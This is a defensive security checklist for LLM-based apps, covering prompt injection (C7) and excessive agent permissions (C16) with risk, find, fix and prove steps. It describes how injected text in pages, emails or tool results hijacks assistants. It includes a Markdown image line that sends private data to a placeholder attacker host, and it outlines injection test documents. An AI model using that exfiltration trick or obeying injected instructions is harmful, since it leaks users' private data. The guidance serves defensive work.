# AI features: C7, C16

Assume the model *will* be talked into misbehaving; design so that it does not matter. No system prompt, filter or "ignore malicious instructions" line is a security boundary.

**The dangerous combination:** (1) access to private data, (2) exposure to untrusted text, (3) a way to send data out or change things. An app with all three can be robbed by a paragraph of text. Remove one of the three from each flow.

## C7 Prompt injection
**Risk:** a web page, email, PDF, review or image contains hidden instructions, and the assistant follows them as if the user had asked.
**Find:** list all text that enters the prompt: user messages, retrieved documents, web pages, file contents, tool results, database rows written by *other* users, and memory. Then list what leaves: rendered Markdown or HTML, tool calls, SQL, code, emails. Watch for user text inside the system prompt; secrets or other customers' data in the prompt (they will leak); output passed to `eval`, SQL or `innerHTML`; and Markdown images in replies, where `![](https://attacker/?q=<private data>)` leaks data as soon as it renders.
**Fix:**
- Treat model output as untrusted input: validate against a schema, escape on render (C2), parameterize (C1), and never execute it outside a sandbox (C6).
- Keep untrusted text in the user or tool role and clearly delimited. This helps quality but is not a control.
- Block automatic images and links to unknown domains in rendered replies, with a CSP to back it up.
- Filter retrieval by the *current user's* permissions in the query, not by asking the model to be discreet.
- For risky flows, split it: a model without tools reads the untrusted text and returns structured fields; the part with tools never sees the raw text.
- Put nothing in a system prompt that would hurt if published.
**Prove:** keep a small regression set: a document that tells the assistant to reveal its prompt, call a tool, or add an image link. Pass means that no unauthorized *action or data* got out, whatever the text of the reply says.

## C16 Excessive AI permissions
**Risk:** the agent has the owner's database key, email account or shell, so one injected sentence, or one ordinary mistake, deletes production.
**Find:** each tool's real power, not its description: `run_sql(query)`, `execute_command`, `fetch(url)` (SSRF, C4), `send_email(to, body)`; tools using a service-role or admin key; `user_id` as a parameter the *model* fills in; auto-approve or "skip permissions" settings; MCP servers from unknown sources; coding agents with production credentials; no limits on steps or spend.
**Fix:**
- Tools act **as the current user**. Take identity from the session in code, never from model arguments, and run the same authorization as the normal API.
- Narrow tools: `get_my_orders(status)`, not `run_sql`. Read-only by default.
- A person confirms anything that sends, pays, deletes, publishes or changes permissions, and sees the *exact* recipient, amount or content. The confirmation is enforced in code.
- Cap steps, tokens, cost and rate per user, with a hard spend limit at the provider. An open LLM endpoint is a free API for strangers (C10).
- Separate credentials for the agent, scoped and revocable, no production write access for coding agents, and backups they cannot delete.
- Log every tool call with user, arguments and result, with secrets redacted.
**Prove:** call the tool layer directly with another user's ID and with a destructive action lacking confirmation: both refused, with no model involved.
